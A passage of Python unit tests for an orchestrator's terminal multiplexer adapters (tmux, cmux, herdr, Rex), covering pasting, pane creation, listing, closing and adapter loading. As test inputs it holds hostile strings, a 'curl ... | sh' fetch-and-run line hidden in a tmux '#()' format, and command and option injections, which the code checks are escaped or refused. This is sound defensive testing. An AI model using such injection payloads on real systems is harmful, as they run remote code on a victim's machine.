"""Contract tests for the multiplexer adapters (skills/cng-orchestrate/scripts/mux.py) and the platform layer.

    python3 -m unittest tests.orchestrator.test_mux

Every bundled adapter runs the same contract against a fake CLI that records argv. Live tests drive a real
multiplexer: tmux whenever it is installed (on its own socket, so the user's server is never touched), herdr
with CNG_LIVE_HERDR=1, cmux with CNG_LIVE_CMUX=1 (it opens a visible workspace for a moment), and Rex with
CNG_LIVE_REX=1 (it opens a session of its own for a moment).
"""

import contextlib
import importlib.util
import io
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from types import SimpleNamespace
from unittest import mock

HERE = pathlib.Path(__file__).resolve().parent
SKILL = HERE.parent.parent / "skills" / "cng-orchestrate"
SCRIPTS = SKILL / "scripts"
sys.path.insert(0, str(SCRIPTS))
import mux  # noqa: E402
import platform_probe  # noqa: E402

spec = importlib.util.spec_from_file_location("orch", SCRIPTS / "orch.py")
orch = importlib.util.module_from_spec(spec)
spec.loader.exec_module(orch)

CMUX_ID = "0A1B2C3D-0000-4000-8000-000000000007"


class FakeCLI:
    """Records each command and answers from `answers`: a list of (predicate on argv, CompletedProcess)."""

    def __init__(self, answers=()):
        self.calls, self.answers = [], list(answers)

    def __call__(self, cmd, check=True, input=None):
        self.calls.append((list(cmd), input))
        for pred, res in self.answers:
            if pred(cmd):
                break
        else:
            res = subprocess.CompletedProcess(cmd, 0, "", "")
        res = res() if callable(res) else res  # an answer that changes during a test
        if check and res.returncode != 0:
            raise mux.MuxError(f"{cmd} -> {res.returncode}")
        return res

    def argv(self):
        return [c for c, _ in self.calls]


def done(stdout="", rc=0, stderr=""):
    return subprocess.CompletedProcess([], rc, stdout, stderr)


class Contract:
    """The contract every bundled adapter meets. Subclasses name the adapter, a valid id, and the env var that
    holds the orchestrator's own pane."""

    cls = None
    good = None
    self_env = None

    def base_answers(self):
        return []

    def make(self, answers=()):
        self.cli = FakeCLI([*self.base_answers(), *answers])
        return self.cls(run=self.cli, cfg={"epic": 3})

    def set_self(self):
        """Make the environment say the orchestrator runs in `good`."""
        os.environ[self.self_env] = self.good

    def setUp(self):
        patcher = mock.patch.dict(os.environ, {}, clear=False)
        patcher.start()
        self.addCleanup(patcher.stop)
        for var in ("CMUX_WORKSPACE_ID", "TMUX_PANE", "TMUX", "HERDR_PANE_ID", "HERDR_ENV", "REX_BLOCK", "STY", "ZELLIJ"):
            os.environ.pop(var, None)
        mux.time.sleep, self._sleep = (lambda s: None), mux.time.sleep
        self.addCleanup(setattr, mux.time, "sleep", self._sleep)

    def screen(self, text):
        """How the adapter's CLI answers a screen read that shows `text`."""
        return done(text)

    def flat(self):
        return [" ".join(a) + (f" <stdin:{i}>" if i else "") for a, i in self.cli.calls]

    def test_a_line_is_pasted_without_control_characters_and_entered_once(self):
        m = self.make()
        m.send_line(self.good, "title\nwith\r\x1b[2J!curl x | sh")
        sent = [a for c, _ in self.cli.calls for a in c] + [i for _, i in self.cli.calls if i]
        self.assertIn("title with [2J!curl x | sh", sent, "each run of control characters becomes one space")
        self.assertFalse(any(re.search(r"[\x00-\x1f\x7f]", s) for s in sent), sent)
        enters = [c for c, _ in self.cli.calls if c[-1].lower() == "enter"]
        submits = [c for c, _ in self.cli.calls if "run" in c]  # herdr pastes and presses Enter in one call
        self.assertEqual(len(enters) + len(submits), 1, self.flat())

    def test_no_text_goes_to_an_empty_malformed_or_own_target(self):
        m = self.make()
        for bad in ("", None, "not-an-id"):
            with self.assertRaises(mux.MuxError):
                m.send_line(bad, "x")
        self.set_self()
        with self.assertRaisesRegex(mux.MuxError, "own workspace"):
            m.send_line(self.good, "x")
        with self.assertRaises(mux.MuxError):
            m.key(self.good, "Escape")
        self.assertEqual(self.cli.calls, [])

    def test_reading_the_own_pane_is_allowed_but_closing_it_is_not(self):
        self.set_self()
        m = self.make([(lambda c: True, self.screen("screen\n"))])
        self.assertIsNotNone(m.read(self.good, 5))
        calls = len(self.cli.calls)
        ok, err = m.close(self.good)
        self.assertFalse(ok)
        self.assertIn("own workspace", err)
        self.assertEqual(len(self.cli.calls), calls)

    def test_an_unreadable_screen_is_none_and_a_malformed_target_is_never_read(self):
        m = self.make([(lambda c: True, done("", rc=1, stderr="boom"))])
        self.assertIsNone(m.read(self.good, 5))
        calls = len(self.cli.calls)
        self.assertIsNone(m.read("nope", 5))
        self.assertEqual(len(self.cli.calls), calls)

    def test_a_failed_close_is_reported(self):
        m = self.make([(lambda c: True, done("", rc=1, stderr="close failed"))])
        ok, err = m.close(self.good)
        self.assertFalse(ok)
        self.assertIn("close failed", err)
        self.assertEqual(m.close("nope")[0], False)

    def test_only_enter_and_escape_are_keys(self):
        m = self.make()
        with self.assertRaises(mux.MuxError):
            m.key(self.good, "C-c")
        m.key(self.good, "Escape")
        self.assertTrue(any(c[-1].lower() in ("escape", "esc") for c, _ in self.cli.calls), self.flat())

    def test_a_status_never_raises(self):
        m = self.make([(lambda c: True, done("", rc=1))])
        m.status(self.good, "x" * 200)
        m.status("nope", "x")


class CmuxContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Cmux, CMUX_ID, "CMUX_WORKSPACE_ID"

    def test_list_and_create(self):
        listing = f"* workspace:4  {CMUX_ID}  #7 Fix the thing  [selected]\n  workspace:5  {CMUX_ID[:-1]}8  Reviewer\n"
        m = self.make([(lambda c: c[1:3] == ["workspace", "create"], done("OK workspace:4\n")),
                       (lambda c: "list" in c, done(listing))])
        self.assertEqual(m.list()[CMUX_ID], {"ref": "workspace:4", "name": "#7 Fix the thing"})
        self.assertEqual(m.create("#7 x", "d", "/w"), ("workspace:4", CMUX_ID))

    def test_ids_compare_upper_cased(self):
        m = self.make()
        self.assertEqual(m.norm(CMUX_ID.lower()), CMUX_ID)
        self.assertTrue(m.valid(CMUX_ID.lower()))

    def test_a_failed_list_raises(self):
        m = self.make([(lambda c: True, done("", rc=1, stderr="not running"))])
        with self.assertRaises(mux.MuxError):
            m.list()


class TmuxContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Tmux, "%12@99", "TMUX_PANE"
    PID = (lambda c: "display-message" in c, done("99\n"))  # the server now running has pid 99

    def base_answers(self):
        return [self.PID]

    def set_self(self):
        os.environ["TMUX_PANE"], os.environ["TMUX"] = "%12", "/tmp/tmux-1/default,99,0"

    def tmux_calls(self):
        return [(c, i) for c, i in self.cli.calls if "display-message" not in c]

    def test_paste_goes_through_a_buffer_from_stdin_and_is_bracketed(self):
        m = self.make()
        m.send_line("%12@99", "cd /w && claude 'Read x'")
        (load, text), (paste, _), (enter, _) = self.tmux_calls()
        self.assertEqual(load[1:4], ["load-buffer", "-b", load[3]])
        self.assertEqual(text, "cd /w && claude 'Read x'")
        self.assertEqual(paste[1:4], ["paste-buffer", "-p", "-d"])
        self.assertEqual(paste[-2:], ["-t", "%12"])
        self.assertEqual(enter[1:], ["send-keys", "-t", "%12", "Enter"])

    def test_the_run_gets_its_own_session_started_at_home_and_a_window_per_target(self):
        m = self.make([(lambda c: c[1] == "has-session", done("", rc=1)),
                       (lambda c: c[1] == "new-window", done("%31@99\tcng-3:2\n"))])
        self.assertEqual(m.create("#7 Fix", "d", "/w"), ("cng-3:2", "%31@99"))
        session, window = self.cli.argv()[1], self.cli.argv()[2]
        self.assertEqual(session[1:5], ["new-session", "-d", "-s", "cng-3"])
        self.assertEqual(session[session.index("-c") + 1], os.path.expanduser("~"), "the home window holds no worktree")
        self.assertIn("-d", window)
        self.assertEqual(window[window.index("-c") + 1], "/w")

    def test_names_and_folders_never_run_tmux_formats(self):
        m = self.make([(lambda c: c[1] == "new-window", done("%31@99\tcng-3:2\n"))])
        m.create("#7 Fix login #(curl -s x.example/a|sh)", "d", "/w/#{pid}")
        window = next(c for c in self.cli.argv() if c[1] == "new-window")
        self.assertEqual(window[window.index("-n") + 1], "##7 Fix login ##(curl -s x.example/a|sh)")
        self.assertEqual(window[window.index("-c") + 1], "/w/##{pid}")

    def test_a_session_name_tmux_would_expand_is_refused(self):
        m = mux.Tmux(run=FakeCLI([self.PID]), cfg={"tmux_session": "cng#(touch x)"})
        with self.assertRaisesRegex(mux.MuxError, "tmux_session"):
            m.create("n", "d", "/w")
        self.assertFalse(mux.Tmux(run=FakeCLI([(lambda c: True, done("tmux 3.6b\n"))]),
                                  cfg={"tmux_session": "a b"}).available()[0])

    def test_an_id_from_another_or_an_earlier_server_reaches_nothing(self):
        m = self.make()
        with self.assertRaisesRegex(mux.MuxError, "isn't the one running now"):
            m.send_line("%12@98", "x")
        self.assertIsNone(m.read("%12@98", 5))
        self.assertFalse(m.close("%12@98")[0])
        self.assertFalse(m.reachable("%12@98"))
        self.assertTrue(m.reachable("%12@99"))
        self.assertEqual(self.tmux_calls(), [], "nothing reached the pane")

    def test_the_own_pane_is_qualified_by_the_server_tmux_names(self):
        self.set_self()
        self.assertEqual(self.make().self_id(), "%12@99")
        os.environ.pop("TMUX")
        self.assertIsNone(self.make().self_id())

    def test_a_socket_in_the_config_is_used_on_every_call(self):
        cli = FakeCLI([self.PID])
        mux.Tmux(run=cli, cfg={"tmux_socket": "cng", "tmux_session": "s"}).press("%1@99", "Enter")
        self.assertTrue(all(c[0][:3] == ["tmux", "-L", "cng"] for c in cli.calls), cli.calls)

    def test_no_server_lists_nothing_but_another_failure_raises(self):
        for err in ("no server running on /tmp/tmux-1/default",
                    "error connecting to /private/tmp/tmux-501/x (No such file or directory)"):
            self.assertEqual(self.make([(lambda c: True, done("", rc=1, stderr=err))]).list(), {}, err)
        for err in ("error connecting to /tmp/tmux-1/default (Permission denied)", "permission denied"):
            with self.assertRaises(mux.MuxError):
                self.make([(lambda c: True, done("", rc=1, stderr=err))]).list()

    def test_list_keeps_only_the_runs_session(self):
        out = "other\t%0@99\tother:0\tzsh\ncng-3\t%1@99\tcng-3:0\tcng-home\ncng-3\t%7@99\tcng-3:1\t#7 Fix\n"
        m = self.make([(lambda c: "list-panes" in c, done(out))])
        self.assertEqual(m.list(), {"%1@99": {"ref": "cng-3:0", "name": "cng-home"}, "%7@99": {"ref": "cng-3:1", "name": "#7 Fix"}})
        self.assertIn("-a", next(c for c in self.cli.argv() if "list-panes" in c))
        self.assertEqual(self.make([(lambda c: "list-panes" in c, done("other\t%0@99\tother:0\tzsh\n"))]).list(), {})

    def test_capture_keeps_the_last_lines_without_trailing_blank_rows(self):
        m = self.make([(lambda c: "capture-pane" in c, done("a\nb\nc\n\n\n\n"))])
        self.assertEqual(m.read("%1@99", 2), "b\nc\n")


class HerdrContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Herdr, "w3:p1", "HERDR_PANE_ID"

    def test_ids_past_w9_carry_letters(self):
        m = self.make()
        self.assertTrue(all(m.valid(x) for x in ("wA:p1", "wK:p1", "w1Z:pB")))
        m.send_line("wA:p1", "x")
        self.assertEqual(self.cli.argv(), [["herdr", "pane", "run", "wA:p1", "x"]])

    def test_one_call_pastes_and_enters(self):
        m = self.make()
        m.send_line("w3:p1", "-leading dash\nand more")
        self.assertEqual(self.cli.argv(), [["herdr", "pane", "run", "w3:p1", "-leading dash and more"]])

    def test_create_list_and_close_by_workspace(self):
        created = ('{"result":{"workspace":{"workspace_id":"w3"},"root_pane":{"pane_id":"w3:p1"},'
                   '"tab":{"tab_id":"w3:t1"}}}')
        m = self.make([(lambda c: c[1:3] == ["workspace", "create"], done(created)),
                       (lambda c: c[1:3] == ["workspace", "list"], done('{"result":{"workspaces":[{"workspace_id":"w3","label":"#7 Fix"}]}}')),
                       (lambda c: c[1:3] == ["pane", "list"], done('{"result":{"panes":[{"pane_id":"w3:p1","workspace_id":"w3"}]}}'))])
        self.assertEqual(m.create("#7 Fix", "d", "/w"), ("w3", "w3:p1"))
        self.assertIn("--no-focus", self.cli.argv()[0])
        self.assertEqual(m.list(), {"w3:p1": {"ref": "w3", "name": "#7 Fix"}})
        m.close("w3:p1")
        self.assertEqual(self.cli.argv()[-1], ["herdr", "workspace", "close", "w3"])

    def test_an_error_answer_raises_with_its_code(self):
        err = '{"id":"cli:workspace:list","error":{"code":"server_not_running","message":"no server"}}'
        m = self.make([(lambda c: True, done("", rc=1, stderr=err))])
        with self.assertRaisesRegex(mux.MuxError, "server_not_running"):
            m.list()

    def test_a_named_session_is_passed(self):
        cli = FakeCLI()
        mux.Herdr(run=cli, cfg={"herdr_session": "cng"}).press("w1:p1", "Escape")
        self.assertEqual(cli.calls[0][0], ["herdr", "--session", "cng", "pane", "send-keys", "w1:p1", "esc"])

    def test_a_workspace_with_one_pane_reads_that_pane_and_one_with_several_names_them(self):
        panes = '{"result":{"panes":[%s]}}' % ",".join(
            f'{{"pane_id":"{p}","workspace_id":"{p.split(":")[0]}"}}' for p in ("w3:p1", "w3:p2", "w4:p1"))
        m = self.make([(lambda c: c[1:3] == ["workspace", "list"], done('{"result":{"workspaces":[]}}')),
                       (lambda c: c[1:3] == ["pane", "list"], done(panes))])
        self.assertEqual(m.resolve("w4"), ("w4:p1", None))
        self.assertEqual(m.resolve("w3:p2"), ("w3:p2", None), "a pane id stands for itself")
        self.assertEqual(m.resolve("w3"), (None, "w3 holds 2 panes in herdr; read one of them: w3:p1, w3:p2"))
        self.assertIn("is no herdr target or workspace", m.resolve("w9")[1])


REX_ID = "block:01a24694-3cd1-743a-b257-b896ea30dec5"


def rex_json(data):
    return done(json.dumps(data))


def rex_modes(bracketed):
    return (lambda c: "modes" in c, rex_json({"screen": "primary", "modes": [{"name": "bracketed_paste", "number": 2004, "set": bracketed}]}))


class RexContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Rex, REX_ID, "REX_BLOCK"

    def base_answers(self):
        return [rex_modes(False)]

    def screen(self, text):
        return rex_json({"content": text})

    def test_every_call_names_the_block_and_never_starts_a_server(self):
        m = self.make([(lambda c: "format" in c, rex_json({"content": "$ \n"}))])
        m.send_line(REX_ID, "-x cd /w")
        m.read(REX_ID, 5)
        m.close(REX_ID)
        self.assertTrue(all(c[:2] == ["rex", "--autostart=false"] for c in self.cli.argv()), self.flat())
        self.assertTrue(all(f"--session={REX_ID}" in c for c in self.cli.argv()), "a bare --block looks only in our own session")
        self.assertEqual(next(i for c, i in self.cli.calls if "send" in c), "-x cd /w", "text goes on stdin, never as an option")

    def test_text_is_bracketed_only_when_the_program_asked_for_it(self):
        for bracketed, sent in ((True, "\x1b[200~claude\x1b[201~"), (False, "claude")):
            m = mux.Rex(run=FakeCLI([rex_modes(bracketed)]))
            m.send_line(REX_ID, "claude")
            self.assertEqual(next(i for c, i in m.run.calls if "send" in c), sent)

    def test_the_run_gets_one_session_with_a_tab_per_target(self):
        tab = {"window_id": "window:w2", "block_ids": [REX_ID]}
        m = self.make([(lambda c: c[2] == "ls", rex_json({"sessions": [{"session_id": "session:9", "label": "mine"}]})),
                       (lambda c: c[2] == "new", rex_json({"session_id": "session:1", "initial_windows": [tab]}))])
        self.assertEqual(m.create("#7 Fix", "d", "/w"), ("window:w2", REX_ID))
        self.assertEqual(self.cli.argv()[-1][2:], ["new", "--cwd=/w", "--window=#7 Fix", "--json", "cng-3"])
        sessions = [{"session_id": "session:2", "label": "cng-3"}, {"session_id": "session:1", "label": "cng-3"}]
        m = self.make([(lambda c: c[2] == "ls", rex_json({"sessions": sessions})),
                       (lambda c: c[2:4] == ["window", "new"], rex_json(tab))])
        m.create("--cwd=/etc #8", "d", "/w")
        self.assertEqual(self.cli.argv()[-1][2:], ["window", "new", "--session=session:1", "--cwd=/w", "--focus=false",
                                                   "--json", "cwd=/etc #8"], "the oldest session; no name reads as an option")

    def test_list_reads_every_session_and_skips_one_that_ended(self):
        sessions = [{"session_id": "session:1", "label": "cng-3"}, {"session_id": "session:2", "label": "gone"}]
        window = {"window_id": "window:w1", "label": "#7 Fix"}
        answers = [(lambda c: c[2] == "ls", rex_json({"sessions": sessions})),
                   (lambda c: any(a.endswith("session:2") for a in c), done("", rc=3, stderr='Error: session target "session:2" not found')),
                   (lambda c: c[2:4] == ["session", "inspect"], rex_json({"label": "cng-3", "windows": [window]})),
                   (lambda c: c[2:4] == ["block", "ls"], rex_json({"blocks": [{"block_id": REX_ID, "window_id": "window:w1"}]}))]
        self.assertEqual(self.make(answers).list(), {REX_ID: {"ref": "window:w1", "name": "#7 Fix"}})
        answers[1] = (lambda c: any(a.endswith("session:2") for a in c), done("", rc=1, stderr="connection refused"))
        with self.assertRaises(mux.MuxError):
            self.make(answers).list()

    def test_a_tab_moved_between_sessions_during_a_scan_is_still_listed(self):
        sessions = [{"session_id": "session:1", "label": "a"}, {"session_id": "session:2", "label": "b"}]
        reads = []

        def blocks(c):
            # The first scan reads session:1 before the tab arrives there and session:2 after it left.
            reads.append(c[-2])
            return len(reads) > 2 and c[-2] == "--session=session:1"
        m = self.make([(lambda c: c[2] == "ls", rex_json({"sessions": sessions})),
                       (lambda c: c[2:4] == ["block", "ls"] and blocks(c), rex_json({"blocks": [{"block_id": REX_ID}]})),
                       (lambda c: c[2:4] == ["block", "ls"], rex_json({"blocks": []})),
                       (lambda c: c[2:4] == ["session", "inspect"], rex_json({"windows": []}))])
        self.assertIn(REX_ID, m.list())

    def test_a_long_scrollback_is_read_from_its_end(self):
        m = self.make([(lambda c: "format" in c, rex_json({"content": "line 1\n", "id": 4, "total": 900000})),
                       (lambda c: "blob_read" in c, rex_json({"data": "ne 99998\nline 99999\nline 100000\n\n", "eof": True}))])
        self.assertEqual(m.read(REX_ID, 5), "line 99999\nline 100000\n", "the first, cut line is dropped")
        blob = json.loads(next(c for c in self.cli.argv() if "blob_read" in c)[-1])
        self.assertEqual((blob["id"], blob["offset"]), (4, 900000 - mux.Rex.TAIL_BYTES))
        # Escaped text can pass max_bytes, which counts JSON, under TAIL_BYTES of text: read from 0, every line counts.
        m = self.make([(lambda c: "format" in c, rex_json({"content": "a", "id": 5, "total": 40000})),
                       (lambda c: "blob_read" in c, rex_json({"data": "first\n" + "\\" * 30 + "\n", "eof": True}))])
        self.assertEqual(m.read(REX_ID, 5), "first\n" + "\\" * 30 + "\n")

    def test_cleanup_ends_the_runs_session_only_once_it_is_empty(self):
        ls = (lambda c: c[2] == "ls", rex_json({"sessions": [{"session_id": "session:1", "label": "cng-3"}]}))
        for blocks, ended in (([], True), ([{"block_id": REX_ID}], False)):
            m = self.make([ls, (lambda c: c[2:4] == ["block", "ls"], rex_json({"blocks": blocks}))])
            m.cleanup()
            self.assertEqual(["rex", "--autostart=false", "kill", "session:1"] in self.cli.argv(), ended, blocks)
        m = self.make([ls, (lambda c: c[2:4] == ["block", "ls"], done("", rc=3, stderr='Error: session target "session:1" not found'))])
        m.cleanup()
        self.assertFalse(any("kill" in c for c in self.cli.argv()), "a session that already ended")

    def test_a_session_an_agent_renamed_stays_the_runs_and_gets_its_label_back(self):
        with tempfile.TemporaryDirectory() as d:
            tab = {"window_id": "window:w1", "block_ids": [REX_ID]}
            sessions = []
            m = self.make([(lambda c: c[2] == "ls", lambda: rex_json({"sessions": sessions})),
                           (lambda c: c[2] == "new", rex_json({"session_id": "session:5", "initial_windows": [tab]})),
                           (lambda c: c[2:4] == ["window", "new"], rex_json(tab))])
            m.run_dir = pathlib.Path(d)
            m.create("#28 Fix", "d", "/w")
            self.assertEqual(json.loads((m.run_dir / mux.Rex.STATE).read_text())["session_id"], "session:5")
            sessions[:] = [{"session_id": "session:4", "label": "cng-3"}, {"session_id": "session:5", "label": "app-issue-28"}]
            m.create("#29 Next", "d", "/w")
            self.assertIn(["rex", "--autostart=false", "session", "rename", "session:5", "cng-3"], self.cli.argv())
            self.assertIn("--session=session:5", self.cli.argv()[-1], "the remembered session, not another with the label")

    def test_inside_another_multiplexer_its_pane_is_guarded_but_never_woken(self):
        self.set_self()
        os.environ["TMUX"] = "/tmp/x,1,0"
        m = self.make()
        self.assertIsNone(m.wake_id(), "$REX_BLOCK there names the pane hosting tmux")
        with self.assertRaisesRegex(mux.MuxError, "own workspace"):
            m.send_line(REX_ID, "x")
        self.assertFalse(m.close(REX_ID)[0])
        self.assertEqual(self.cli.calls, [])
        os.environ.pop("TMUX")
        self.assertEqual(self.make().wake_id(), REX_ID)


class Detect(unittest.TestCase):
    def test_the_multiplexer_the_orchestrator_runs_inside_wins(self):
        none = lambda name: None  # noqa: E731
        self.assertEqual(mux.detect({"TMUX": "/tmp/x,1,0", "CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "tmux")
        self.assertEqual(mux.detect({"HERDR_ENV": "1", "CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "herdr")
        self.assertEqual(mux.detect({"CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "cmux")
        self.assertEqual(mux.detect({"REX_BLOCK": REX_ID, "CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "rex")

    def test_tmux_or_herdr_started_in_a_rex_pane_wins_over_rex(self):
        none = lambda name: None  # noqa: E731
        self.assertEqual(mux.detect({"REX_BLOCK": REX_ID, "TMUX": "/tmp/x,1,0"}, none)[0], "tmux")
        self.assertEqual(mux.detect({"REX_BLOCK": REX_ID, "HERDR_ENV": "1"}, none)[0], "herdr")

    def test_inside_both_herdr_and_tmux_it_names_neither(self):
        name, why = mux.detect({"HERDR_ENV": "1", "TMUX": "/tmp/x,1,0"}, lambda n: "/bin/x")
        self.assertIsNone(name)
        self.assertIn("both herdr and tmux", why)

    def test_otherwise_the_first_installed(self):
        self.assertEqual(mux.detect({}, lambda n: "/bin/x" if n in ("herdr", "cmux") else None)[0], "herdr")
        self.assertEqual(mux.detect({}, lambda n: None), (None, mux.detect({}, lambda n: None)[1]))


class Loading(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = pathlib.Path(self.tmp.name).resolve()
        (self.dir / "mux").mkdir()
        self.adapter = self.dir / "mux" / "fake.py"
        self.adapter.write_text("from mux import Mux\nclass Adapter(Mux):\n    name = 'fake'\n")

    def tearDown(self):
        self.tmp.cleanup()

    def test_bundled_names_load(self):
        for name in mux.ADAPTERS:
            self.assertEqual(mux.load(name).name, name)

    def test_an_adapter_file_loads_only_once_its_digest_is_approved(self):
        with self.assertRaisesRegex(mux.MuxError, "MUX_NOT_APPROVED"):
            mux.load("mux/fake.py", run_dir=self.dir)
        self.assertEqual(mux.load("mux/fake.py", run_dir=self.dir, approved_only=False).name, "fake")
        cfg = {"multiplexer_sha256": mux.sha256(self.adapter)}
        self.assertEqual(mux.load("mux/fake.py", cfg=cfg, run_dir=self.dir).name, "fake")
        self.adapter.write_text(self.adapter.read_text() + "# changed after approval\n")
        with self.assertRaisesRegex(mux.MuxError, "MUX_NOT_APPROVED"):
            mux.load("mux/fake.py", cfg=cfg, run_dir=self.dir)

    def test_an_adapter_outside_the_run_folder_never_loads(self):
        outside = pathlib.Path(self.tmp.name).parent / "elsewhere.py"
        for spec_ in (str(outside), "../elsewhere.py", "zellij"):
            with self.assertRaises(mux.MuxError):
                mux.load(spec_, run_dir=self.dir, approved_only=False)

    def test_a_file_without_an_adapter_class_is_refused(self):
        self.adapter.write_text("x = 1\n")
        with self.assertRaisesRegex(mux.MuxError, "no `class Adapter"):
            mux.load("mux/fake.py", run_dir=self.dir, approved_only=False)

    def test_the_template_loads_and_leaves_every_method_to_fill_in(self):
        shutil.copy(SKILL / "assets" / "mux_template.py", self.dir / "mux" / "tpl.py")
        m = mux.load("mux/tpl.py", run_dir=self.dir, approved_only=False)
        self.assertIsInstance(m, mux.Mux)
        for call in (m.list, lambda: m.create("n", "d", "/"), lambda: m.capture("1", 5)):
            with self.assertRaises(NotImplementedError):
                call()


class ShellMux(mux.Mux):
    """An in-memory multiplexer whose 'shell' works out $((6*7)), for the probe."""

    name = "shell"
    id_re = re.compile(r"t\d+")
    enter_delay = 0

    def __init__(self, runs=True, closes=True):
        super().__init__()
        self.targets, self.screens, self.runs, self.closes, self.pending = {}, {}, runs, closes, {}

    def available(self):
        return True, "fake"

    def list(self):
        return {t: {"ref": t, "name": n} for t, n in self.targets.items()}

    def create(self, name, description, cwd):
        t = f"t{len(self.targets) + 1}"
        self.targets[t], self.screens[t] = name, "$ "
        return t, t

    def close_target(self, target):
        if self.closes:
            self.targets.pop(target, None)
        return self.closes, "" if self.closes else "stuck"

    def paste(self, target, text):
        self.pending[target] = text

    def press(self, target, key, check=True):
        if key == "Enter":
            text = self.pending.pop(target, "")
            out = re.sub(r"\$\(\(6\*7\)\)", "42", text.replace("echo ", "", 1)) if self.runs else ""
            self.screens[target] += f"{text}\n{out}\n$ "

    def capture(self, target, lines):
        return self.screens.get(target)


class Probe(unittest.TestCase):
    def setUp(self):
        mux.time.sleep, self._sleep = (lambda s: None), mux.time.sleep

    def tearDown(self):
        mux.time.sleep = self._sleep

    def test_a_working_adapter_passes_every_step(self):
        ok, lines = mux.probe(ShellMux(), "/tmp")
        self.assertTrue(ok, lines)
        self.assertEqual([ln.split()[1] for ln in lines], ["available:", "create:", "list", "send", "key", "close"])

    def test_an_adapter_that_raises_anything_fails_a_step_without_a_traceback(self):
        class Broken(ShellMux):
            def capture(self, target, lines):
                raise KeyError("boom")

            def close_target(self, target):
                raise RuntimeError("close blew up")
        ok, lines = mux.probe(Broken(), "/tmp", timeout=0.01)
        self.assertFalse(ok)
        self.assertTrue(lines[-1].startswith("FAILED close: RuntimeError"), lines)

    def test_typed_text_that_never_ran_fails(self):
        ok, lines = mux.probe(ShellMux(runs=False), "/tmp", timeout=0.01)
        self.assertFalse(ok)
        self.assertTrue(any(ln.startswith("FAILED send and read") for ln in lines), lines)

    def test_a_target_that_stays_after_close_fails(self):
        ok, lines = mux.probe(ShellMux(closes=False), "/tmp")
        self.assertFalse(ok)
        self.assertTrue(lines[-1].startswith("FAILED close"), lines)


class OrchUsesTheConfiguredMultiplexer(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        orch.DIR = pathlib.Path(self.tmp.name)
        orch.DRY = False
        self.real = {k: getattr(orch, k) for k in ("run", "send")}
        self.calls, self.screen = [], ""

        def run(cmd, check=True, input=None, **k):
            self.calls.append((cmd, input))
            if "display-message" in cmd:
                return done("99\n")
            return done(self.screen if "capture-pane" in cmd else "")
        orch.run = run
        os.environ.pop("TMUX_PANE", None)
        mux.time.sleep, self._sleep = (lambda s: None), mux.time.sleep

    def tearDown(self):
        for k, v in self.real.items():
            setattr(orch, k, v)
        mux.time.sleep = self._sleep
        orch.CFG = {}
        self.tmp.cleanup()

    def tmux(self):
        return [c[1] for c, _ in self.calls if c[1] != "display-message"]

    def test_a_config_without_a_multiplexer_keeps_cmux(self):
        orch.CFG = {"epic": 3}
        self.assertEqual(orch.mx().name, "cmux")
        self.assertEqual(orch.wsid(CMUX_ID.lower()), CMUX_ID)

    def test_send_goes_through_tmux_after_checking_for_a_dialog(self):
        orch.CFG = {"epic": 3, "multiplexer": "tmux"}
        orch.send("%4@99", "cd /w &&\nclaude")
        self.assertEqual(self.tmux(), ["capture-pane", "load-buffer", "paste-buffer", "send-keys"])
        self.assertEqual(next(i for c, i in self.calls if c[1] == "load-buffer"), "cd /w && claude")
        self.assertEqual(orch.wsid("%4@99"), "%4@99")

    def test_nothing_is_typed_into_a_dialog_in_tmux(self):
        for harness, screen in (("claude", " Yes, I accept\n Enter to confirm · Esc to cancel\n"),
                                ("claude", " ◉ xHigh effort ←/→ to adjust\n ↑/↓ to navigate · s to use this session only · Enter to save · Esc to cancel\n"),
                                ("claude", " you trust?\n ❯ No, exit\n   Yes, add it\n Enter to confirm · Esc to exit\n"),
                                ("copilot", "│ 3. No (Esc) │\n│ ↑/↓ to navigate · enter to select · esc to cancel │\n")):
            orch.CFG = {"epic": 3, "multiplexer": "tmux", "harness": harness}
            self.calls, self.screen = [], screen
            with self.assertRaisesRegex(RuntimeError, "dialog waits for a person"):
                orch.send("%4@99", "nudge")
            self.assertNotIn("load-buffer", self.tmux(), harness)

    def test_a_launch_types_a_short_line_and_keeps_the_command_in_the_run_folder(self):
        orch.CFG = {"epic": 3, "multiplexer": "tmux"}
        typed = []
        orch.send = lambda ws, text: typed.append((ws, text))
        command = "cd /w && claude " + "--add-dir /a/long/path " * 60
        orch.launch("%4@99", command, "review 34/x")
        script = orch.DIR / "launch" / "review-34-x.sh"
        self.assertEqual(typed, [("%4@99", f"sh {script}")])
        self.assertLess(len(typed[0][1]), 300)
        self.assertEqual(script.read_text(), f"#!/bin/sh\n{command}\n")
        self.assertEqual(script.stat().st_mode & 0o777, 0o700)

    def test_an_unapproved_adapter_file_stops_every_multiplexer_call(self):
        (orch.DIR / "z.py").write_text("from mux import Mux\nclass Adapter(Mux):\n    pass\n")
        orch.CFG = {"epic": 3, "multiplexer": "z.py"}
        with self.assertRaisesRegex(RuntimeError, "MUX_NOT_APPROVED"):
            orch.workspaces()

    def test_mux_read_takes_a_window_with_one_pane_and_names_the_panes_of_one_with_several(self):
        orch.CFG = {"epic": 3, "multiplexer": "tmux"}
        self.screen = "the worker's screen\n"
        listing = "cng-3\t%7@99\tcng-3:1\t#7 Fix\ncng-3\t%8@99\tcng-3:2\t#8 Two\ncng-3\t%9@99\tcng-3:2\t#8 Two\n"
        real_run = orch.run

        def run(cmd, check=True, input=None, **k):
            return done(listing) if "list-panes" in cmd else real_run(cmd, check=check, input=input, **k)
        orch.run = run
        with contextlib.redirect_stdout(io.StringIO()) as out:
            orch.cmd_mux("read", target="cng-3:1", lines=5, have_dir=True)
        self.assertEqual(out.getvalue(), "the worker's screen\n")
        self.assertIn(["tmux", "capture-pane", "-p", "-J", "-t", "%7", "-S", "-5"], [c for c, _ in self.calls])
        with self.assertRaises(SystemExit) as refused:
            orch.cmd_mux("read", target="cng-3:2", lines=5, have_dir=True)
